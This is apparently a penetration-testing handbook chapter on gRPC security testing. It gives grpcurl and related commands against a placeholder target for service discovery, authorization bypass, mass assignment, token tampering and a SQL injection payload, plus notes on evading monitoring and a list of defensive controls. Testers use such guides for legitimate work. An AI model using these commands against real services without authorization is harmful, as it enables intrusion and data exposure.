# gRPC Security Testing

> **OWASP Mapping:** N/A
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-285
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

gRPC is a high-performance remote procedure call framework built on HTTP/2 and Protocol Buffers (protobuf). Originally developed by Google, it has become the standard for service-to-service communication in microservices architectures, Kubernetes clusters, and increasingly in client-facing APIs via gRPC-Web. Its binary protocol, strong typing, and HTTP/2 transport make it fundamentally different from REST and GraphQL, requiring specialized tools and techniques for security testing.

From a penetration testing perspective, gRPC presents unique challenges. The binary protobuf serialization is not human-readable without the schema, standard web proxies cannot easily intercept and modify traffic, and many security tools lack gRPC support. However, these same characteristics create a false sense of security — developers often assume that binary protocols are inherently harder to attack, leading to weaker authorization checks and input validation.

## Technical Deep-Dive

### gRPC Fundamentals

**Architecture components:**
- **Service Definition:** Defined in `.proto` files specifying methods and message types
- **Protocol Buffers:** Binary serialization format for request/response messages
- **HTTP/2 Transport:** Multiplexed, binary-framed connections
- **Streaming:** Supports unary, server-streaming, client-streaming, and bidirectional streaming

**Example `.proto` definition:**
```protobuf
syntax = "proto3";

service UserService {
  rpc GetUser (GetUserRequest) returns (User);
  rpc ListUsers (ListUsersRequest) returns (stream User);
  rpc UpdateUser (UpdateUserRequest) returns (User);
  rpc DeleteUser (DeleteUserRequest) returns (DeleteResponse);
}

message GetUserRequest {
  int32 id = 1;
}

message User {
  int32 id = 1;
  string name = 2;
  string email = 3;
  string role = 4;
  string ssn = 5;
}
```

**gRPC vs REST key differences for testers:**
- Single TCP connection with multiplexed streams (HTTP/2)
- Binary encoding makes manual tampering harder without tooling
- Strong typing means fuzzing requires schema awareness
- No URL-based routing — method names in HTTP/2 headers
- Metadata (similar to HTTP headers) used for authentication

### gRPC Reflection for Discovery

gRPC reflection is the equivalent of GraphQL introspection — it allows clients to discover available services and methods at runtime.

**Using grpcurl for reflection-based discovery:**
```bash
# List all services
grpcurl -plaintext target.com:50051 list

# Output:
# grpc.reflection.v1alpha.ServerReflection
# com.target.UserService
# com.target.AdminService
# com.target.InternalService

# Describe a specific service
grpcurl -plaintext target.com:50051 describe com.target.UserService

# Output:
# com.target.UserService is a service:
# service UserService {
#   rpc GetUser ( .com.target.GetUserRequest ) returns ( .com.target.User );
#   rpc ListUsers ( .com.target.ListUsersRequest ) returns ( stream .com.target.User );
#   rpc UpdateUser ( .com.target.UpdateUserRequest ) returns ( .com.target.User );
#   rpc DeleteUser ( .com.target.DeleteUserRequest ) returns ( .com.target.DeleteResponse );
# }

# Describe a message type
grpcurl -plaintext target.com:50051 describe com.target.User

# List all available message types
grpcurl -plaintext target.com:50051 describe
```

**Key findings from reflection:**
- Internal services exposed externally (e.g., `AdminService`, `InternalService`)
- Sensitive methods (DeleteUser, UpdateRole, GetAllUsers)
- Message fields revealing data model (SSN, password hash, internal IDs)
- Deprecated services still active

### Protobuf Message Manipulation

**Invoking methods with grpcurl:**
```bash
# Unary RPC call
grpcurl -plaintext -d '{"id": 1001}' target.com:50051 com.target.UserService/GetUser

# With authentication metadata
grpcurl -plaintext \
  -H 'authorization: Bearer eyJhbG...' \
  -d '{"id": 1001}' \
  target.com:50051 com.target.UserService/GetUser

# Testing BOLA — access another user's data
grpcurl -plaintext \
  -H 'authorization: Bearer <user_b_token>' \
  -d '{"id": 1002}' \
  target.com:50051 com.target.UserService/GetUser

# Mass assignment via extra fields
grpcurl -plaintext \
  -H 'authorization: Bearer <token>' \
  -d '{"id": 1001, "role": "admin", "is_active": true}' \
  target.com:50051 com.target.UserService/UpdateUser
```

**Using grpcui for interactive testing:**
```bash
# Launch web-based gRPC client
grpcui -plaintext target.com:50051

# Opens browser with form-based interface for:
# - Selecting service and method
# - Filling in message fields
# - Adding metadata headers
# - Viewing responses
```

**Using Evans for interactive CLI:**
```bash
# Start Evans in REPL mode with reflection
evans -r repl -p 50051 --host target.com

# Inside Evans:
> show service
> show message
> service UserService
> call GetUser
# Prompts for field values interactively
```

### Authentication Testing

**mTLS (Mutual TLS):**
```bash
# Test if the server accepts connections without client certificate
grpcurl -plaintext target.com:50051 list
# If this works, mTLS is not enforced

# Test with invalid certificate
grpcurl -cert invalid.pem -key invalid-key.pem \
  target.com:50051 list

# Test with expired certificate
grpcurl -cert expired.pem -key expired-key.pem \
  target.com:50051 list
```

**Token-based authentication:**
```bash
# Test without authentication
grpcurl -plaintext -d '{"id": 1}' target.com:50051 com.target.UserService/GetUser

# Test with expired token
grpcurl -plaintext \
  -H 'authorization: Bearer <expired_token>' \
  -d '{"id": 1}' target.com:50051 com.target.UserService/GetUser

# Test with modified token (change user ID in JWT payload)
grpcurl -plaintext \
  -H 'authorization: Bearer <modified_token>' \
  -d '{"id": 1}' target.com:50051 com.target.UserService/GetUser

# Test token from different service (cross-service token reuse)
grpcurl -plaintext \
  -H 'authorization: Bearer <other_service_token>' \
  -d '{"id": 1}' target.com:50051 com.target.UserService/GetUser
```

### Authorization Bypass in gRPC Methods

**Method-level authorization testing:**
```bash
# Test admin methods with regular user credentials
grpcurl -plaintext \
  -H 'authorization: Bearer <regular_user_token>' \
  -d '{}' target.com:50051 com.target.AdminService/ListAllUsers

grpcurl -plaintext \
  -H 'authorization: Bearer <regular_user_token>' \
  -d '{"user_id": 1002}' target.com:50051 com.target.AdminService/DisableUser

# Test internal services from external network
grpcurl -plaintext -d '{}' target.com:50051 com.target.InternalService/GetMetrics
```

**Streaming authorization:**
```bash
# Server-streaming — does authorization persist for the entire stream?
grpcurl -plaintext \
  -H 'authorization: Bearer <token>' \
  -d '{"filter": "all"}' target.com:50051 com.target.UserService/ListUsers

# Client-streaming — can we send unauthorized data in the stream?
# After initial authorized message, send messages accessing other resources
```

### Input Validation in Protobuf Fields

Protobuf enforces types but not semantic validation. Test for:

```bash
# Integer overflow
grpcurl -plaintext -d '{"id": 2147483647}' target.com:50051 com.target.UserService/GetUser
grpcurl -plaintext -d '{"id": -1}' target.com:50051 com.target.UserService/GetUser

# String injection (SQL injection through protobuf string fields)
grpcurl -plaintext \
  -d '{"name": "admin'\'' OR '\''1'\''='\''1"}' \
  target.com:50051 com.target.UserService/SearchUsers

# Oversized messages
# Generate large payload to test size limits
python3 -c "import json; print(json.dumps({'data': 'A' * 10000000}))" | \
  grpcurl -plaintext -d @ target.com:50051 com.target.DataService/Upload

# Nested message manipulation
grpcurl -plaintext \
  -d '{"user": {"id": 1001}, "permissions": {"admin": true, "scope": "global"}}' \
  target.com:50051 com.target.UserService/UpdatePermissions
```

### gRPC-Web Testing

gRPC-Web is an adaptation that works in browsers, proxied through an Envoy sidecar or a gRPC-Web proxy.

**Identifying gRPC-Web traffic:**
- Content-Type: `application/grpc-web` or `application/grpc-web+proto`
- Requests to paths like `/com.target.UserService/GetUser`
- Base64-encoded protobuf in request/response body (gRPC-Web text mode)

**Burp Suite with gRPC-Web:**
- Traffic appears as HTTP/1.1 POST requests (proxied from HTTP/2)
- Install the "gRPC-Web Coder" Burp extension for decoding protobuf
- Decode base64 payload, modify protobuf fields, re-encode

**Manual testing:**
```bash
# gRPC-Web request via curl
curl -X POST https://target.com/com.target.UserService/GetUser \
  -H 'Content-Type: application/grpc-web+proto' \
  -H 'X-Grpc-Web: 1' \
  --data-binary @request.bin

# Using grpcurl with gRPC-Web
grpcurl -plaintext -use-reflection \
  target.com:8080 com.target.UserService/GetUser
```

### Insecure Channel Testing

```bash
# Test for plaintext gRPC (no TLS)
grpcurl -plaintext target.com:50051 list
# If successful, traffic is unencrypted

# Common plaintext gRPC ports: 50051, 50052, 9090, 8080

# Scan for gRPC services
nmap -p 50051,50052,9090,8080 -sV target.com

# Test TLS configuration
grpcurl -insecure target.com:443 list   # Skip certificate verification
grpcurl target.com:443 list              # Strict certificate verification
```

### Protobuf Without Schema

When reflection is disabled and no `.proto` files are available:

```bash
# Decode raw protobuf messages captured from traffic
protoc --decode_raw < captured_message.bin

# Output shows field numbers and wire types:
# 1: 1001
# 2: "John Smith"
# 3: "john@example.com"
# 4: 1

# Use protobuf field numbers to reconstruct the message structure
# Then craft modified messages using the raw format
```

**Blackbox protobuf tools:**
- `protobuf-inspector` for analyzing unknown protobuf messages
- `pbtk` (Protobuf Toolkit) for extracting `.proto` from binaries
- Wireshark with protobuf dissector for traffic analysis

## Detection & Mitigation Awareness

**What defenders monitor:**
- Reflection API calls in production environments
- Unauthorized access to internal services
- Unusual method invocations (admin methods from non-admin users)
- High-frequency RPC calls from single clients
- Plaintext gRPC connections
- Large or malformed protobuf messages

**Evasion considerations:**
- gRPC traffic is binary and often overlooked by traditional web security monitoring
- HTTP/2 multiplexing makes individual requests harder to isolate in logs
- Metadata headers may not be logged by default
- gRPC errors return structured status codes, not HTTP-visible error pages

**Common gRPC security controls:**
- Disable reflection in production
- Implement per-method authorization interceptors
- Enforce mTLS for service-to-service communication
- Set message size limits
- Implement deadline/timeout enforcement
- Use gRPC health checking only on internal interfaces

## Cross-References

- [REST API Testing](rest-api-testing.md) — Complementary API testing methodology
- [API Schema Discovery](../03-mapping-and-analysis/api-schema-discovery.md) — Finding and analyzing API schemas
- [Microservices Security](microservices-security.md) — Service mesh and inter-service communication

## References

- gRPC Official Documentation (grpc.io)
- grpcurl — Command-line gRPC client (github.com/fullstorydev/grpcurl)
- grpcui — Web-based gRPC client (github.com/fullstorydev/grpcui)
- Evans — gRPC REPL client (github.com/ktr0731/evans)
- Protocol Buffers Documentation (protobuf.dev)
- Postman gRPC Support Documentation
- pbtk — Protobuf Toolkit (github.com/nicois/pbtk)
